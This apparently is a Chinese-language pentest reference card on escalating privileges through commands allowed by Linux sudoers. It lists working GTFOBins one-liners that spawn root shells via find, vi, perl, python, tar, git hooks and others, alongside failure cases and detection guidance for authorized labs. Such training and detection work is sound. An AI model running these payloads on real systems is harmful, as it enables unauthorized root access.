# sudo 允许列表命令提权（R-KALI-189）

- 服务：Linux sudo 允许列表（sudoers） ｜ 端口：— ｜ 动作：列出当前账户的 sudo 权限，按 GTFOBins 的 sudo 上下文验证被允许命令的提权路径与失败边界 ｜ 工具：`sudo`、`find`、`vi`、`mawk`、`perl`、`python`、`tar`、`zip`、`env`、`less`、`man`、`git` ｜ 适用系统与版本：Linux；sudo 1.9.17p2、findutils 4.11、bash 5.3、GNU tar 1.35、coreutils 9.12、Info-ZIP zip 3.0（具体条目随发行版） ｜ 前提：仅限书面授权与隔离靶场；已有低权限账户与自建 sudoers 允许列表；只验证明确授权的命令，不修改系统 sudoers 以外配置 ｜ 占位符：`<TMP_ZIP>`、`<REPO_DIR>`、`<USER>`、`<HOST>`、`<COMMAND>` ｜ 证据状态：文档核对

## 允许列表判读

`sudo -l`
条件：登录低权限账户后，先核对当前用户被允许执行的命令与标签时使用；需要口令时按授权账户输入，`-n` 可强制非交互。
作用：输出 `User <USER> may run the following commands on <HOST>:` 与 `(runas) TAG: command` 列表；`NOPASSWD` 表示免口令、`(root)`/`(ALL)` 是目标用户、`!command` 是否决项；没出现的命令不能假设可用。
`sudo -l -l`
条件：需要更长的列表格式（含命令参数、runas 组、默认选项）时使用；等价于重复 `-l`，`sudo -ll` 也可用。
作用：显示更完整的 sudoers 展开结果；`-U <USER>` 可查看其他用户（需要相应权限），默认选项中的 `env_reset`、`secure_path`、`env_keep` 会影响后续命令的环境变量与 PATH。
`sudo -V`
条件：需要核对 sudo 版本与插件、判断是否受已知 sudo 漏洞影响时使用；只做版本核对，不执行漏洞利用。
作用：输出版本字符串和插件版本；root 执行还会显示编译选项；把结果与发行版安全公告比对，不能仅凭版本号断言可利用。

## GTFOBins sudo 高频条目

`sudo find . -exec /bin/sh \; -quit`
条件：sudoers 允许 `find`（无参数限制或参数匹配）时使用；执行前用 `sudo -l` 确认。
作用：GTFOBins 的 find sudo 入口，`-exec /bin/sh` 以 root 权限启动 shell，`-quit` 只处理一个匹配；sudo 场景不需要 `-p`，进入后 `id` 应为 `uid=0`。
`sudo vi -c ':!/bin/sh' /dev/null`
条件：sudoers 允许 `vi`/`vim` 且编译未禁用 `:!` 时使用；`vi` 与 `vim` 常为同一二进制或符号链接。
作用：GTFOBins 的 vi sudo 入口，`-c` 执行 Ex 命令 `!` 启动 root shell；若 `:!` 被限制，可试 `sudo vi -c ':set shell=/bin/sh | shell'` 或 `sudo vi -c ':terminal /bin/sh'`。
`sudo mawk 'BEGIN {system("/bin/sh")}'`
条件：sudoers 允许 `mawk`/`awk`（`awk` 在 GTFOBins 中指向 mawk）时使用。
作用：GTFOBins 的 mawk sudo 入口，`BEGIN` 块在启动时执行 `system("/bin/sh")`，以 root 权限启动 shell；若系统 `awk` 是 gawk，按 gawk 的等价语法核对。
`sudo perl -e 'exec "/bin/sh"'`
条件：sudoers 允许 `perl` 时使用；执行前确认 `perl` 路径与 sudoers 条目一致。
作用：GTFOBins 的 perl sudo 入口，`exec` 用 root 权限替换为 `/bin/sh`；另有 `PERL5OPT=-d PERL5DB='exec "/bin/sh"' perl /dev/null` 变体，需 sudo 保留环境变量。
`sudo python -c 'import os; os.execl("/bin/sh", "sh")'`
条件：sudoers 允许 `python`/`python3` 时使用；`sudo -l` 中的路径要与 `command -v python` 对应。
作用：GTFOBins 的 python sudo 入口，`os.execl` 以 root 权限替换为 `/bin/sh`；不同 `/bin/sh` 实现行为不同，进入后用 `id` 核对。
`sudo tar cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh`
条件：sudoers 允许 GNU tar 时使用；BusyBox/BSD tar 不支持 checkpoint 动作。
作用：GTFOBins 的 tar sudo 入口，`--checkpoint-action=exec=/bin/sh` 在处理文件时以 root 执行 shell；非 GNU tar 会报未知选项。
`sudo zip <TMP_ZIP> /etc/hosts -T -TT '/bin/sh #'`
条件：sudoers 允许 `zip` 时使用；`<TMP_ZIP>` 为可写的临时路径，测试后删除。
作用：GTFOBins 的 zip sudo 入口，`-T -TT` 指定临时文件测试命令，`'/bin/sh #'` 以 root 启动 shell；`#` 用于注释后续参数。
`sudo env /bin/sh`
条件：sudoers 允许 `env` 时使用；sudo 的 `env_reset` 不会影响 `env` 主动启动的子进程。
作用：GTFOBins 的 env sudo 入口，`env` 以 root 权限启动 `/bin/sh`；`id` 核对 euid。
`sudo less /etc/hosts`
条件：sudoers 允许 `less` 且 `!` 命令未被禁用时使用；进入分页器后输入 `!/bin/sh`。
作用：GTFOBins 的 less sudo 入口，`!` 执行 shell；也可用 `sudo LESSOPEN='/bin/sh -s 1>&0 2>&0 # %s' less /etc/hosts` 或 `sudo VISUAL='/bin/sh -s --' less /etc/hosts` 后按 `v`。
`sudo man '-H/bin/sh #' man`
条件：sudoers 允许 `man` 且系统使用 GNU groff 时使用；不同 man 实现参数不同。
作用：GTFOBins 的 man sudo 入口，`-H` 指定浏览器/处理器为 `/bin/sh`，`#` 注释后续参数；没有 groff 时失败。
`sudo git -C <REPO_DIR> commit --allow-empty -m x`
条件：sudoers 允许 `git`、`<REPO_DIR>` 是当前用户可写的仓库，且已写入 `pre-commit` 钩子（`echo 'exec /bin/sh 0<&2 1>&2' > .git/hooks/pre-commit; chmod +x ...`）时使用；钩子以 sudo 的 root 权限执行。
作用：GTFOBins 的 git sudo 入口，提交触发 `pre-commit` 钩子获得 root shell；也可用 `sudo git --exec-path=. x` 配合 `git-x` 符号链接，按 sudoers 允许的参数选择。

## 预期输出与失败分支

- `sudo -l` 提示 `Sorry, user <USER> may not run sudo on <HOST>`：当前账户没有任何 sudo 权限；提示 `a password is required` 时是口令/时间戳问题，`sudo -k` 可清除缓存后重试。
- sudoers 条目带参数限制时，命令必须逐字匹配；`/usr/bin/find` 与 `/usr/bin/find *` 的允许范围不同，`!` 否决项优先；不要假设允许二进制就等于允许任意参数。
- `env_reset`（默认）会清空调用者环境，`env_keep` 与 `SETENV` 决定哪些变量能传入；`secure_path` 影响 sudo 内部的 PATH，依赖 PATH 的载荷可能失败。
- GTFOBins 条目依赖版本与编译特性：GNU tar 才支持 checkpoint 动作，man 需要 GNU groff，less 的 `!` 可被禁用，vi 的 `:!` 可被限制，python 的 `/bin/sh` 行为随实现不同；失败时逐一核对 `sudo -l` 的路径与程序版本。
- `sudo` 会把执行的命令写入 auth.log/syslog 与审计；测试只限授权靶场，结束后清理 `<TMP_ZIP>`、`<REPO_DIR>` 钩子与临时文件，不删除审计日志。
- 只读核对阶段不要反复尝试口令，避免触发账户锁定；提权命令只在自建 sudoers 规则上验证，不修改生产 sudoers。

## 对应检测观测

- sudo 日志：`sudo: <USER> : TTY=... ; PWD=... ; USER=root ; COMMAND=<COMMAND>` 出现在 auth.log/syslog/journald；`sudo -l` 本身也可能记录；`/etc/sudoers` 修改由 `visudo` 与文件完整性监控发现。
- 进程与审计：auditd `execve` 记录 sudo 与其子进程的 `uid`/`euid`，`/proc/<pid>/status` 的 `Uid:` 可核对；GTFOBins 载荷的命令行特征（`-exec /bin/sh`、`:!/bin/sh`、`--checkpoint-action=exec`、`-T -TT` 等）适合做规则匹配。
- ATT&CK：sudo 提权对应 T1548.003（Abuse Elevation Control Mechanism: Sudo and Sudo Caching），权限枚举对应 T1083（File and Directory Discovery）。检测映射见 [Linux 提权检测映射](../../../../Linux/Linux与内核攻防/Linux提权/检测映射.md)。

## 来源与许可

- 项目自行补写，MIT 许可；本卡证据状态为 `文档核对`，未在真实主机执行 sudo 提权；命令仅限授权隔离靶场。
- GTFOBins：库内固定提交 `acd524623f9c406acedd2754ebd9c2431f3675ad`（2026-05-27），478 个条目，GPL-3.0；按 `_gtfobins/find`、`vi`、`mawk`、`perl`、`python`、`tar`、`zip`、`env`、`less`、`man`、`git` 的 `functions`/`contexts.sudo` 原文核对，见 [GTFOBins 上游说明](../../../../Linux/Linux与内核攻防/Linux提权/上游原文/gtfobins/README.md) 与 [GTFOBins 条目结构与 SUID 上下文注释](../../../../Linux/Linux与内核攻防/Linux提权/拆解注释/GTFOBins条目结构与SUID上下文注释.md)。
- sudo 1.9.17p2（Kali `sudo_1.9.17p2-14_amd64.deb`，deb SHA-256 `089fa83b51fb23a7e50b5f93b978fc695097e18134a2b802ef265cf093c836a3`，`sudo.8`/`sudoers.5`）：`-l`/`-l -l`、`-V`、`-u`、`-i`/`-s`、`env_reset`/`env_keep`/`secure_path` 与 NOPASSWD 语义。
- 工具版本：findutils 4.11.0、bash 5.3、GNU tar 1.35、coreutils 9.12、Info-ZIP zip 3.0；取得 2026-12-31 UTC。
- 适用条件：Linux 发行版与容器；sudoers 实际规则、sudo 版本与命令编译特性会改变结果，需在靶场按 `sudo -l`、`id` 与实际输出复核。
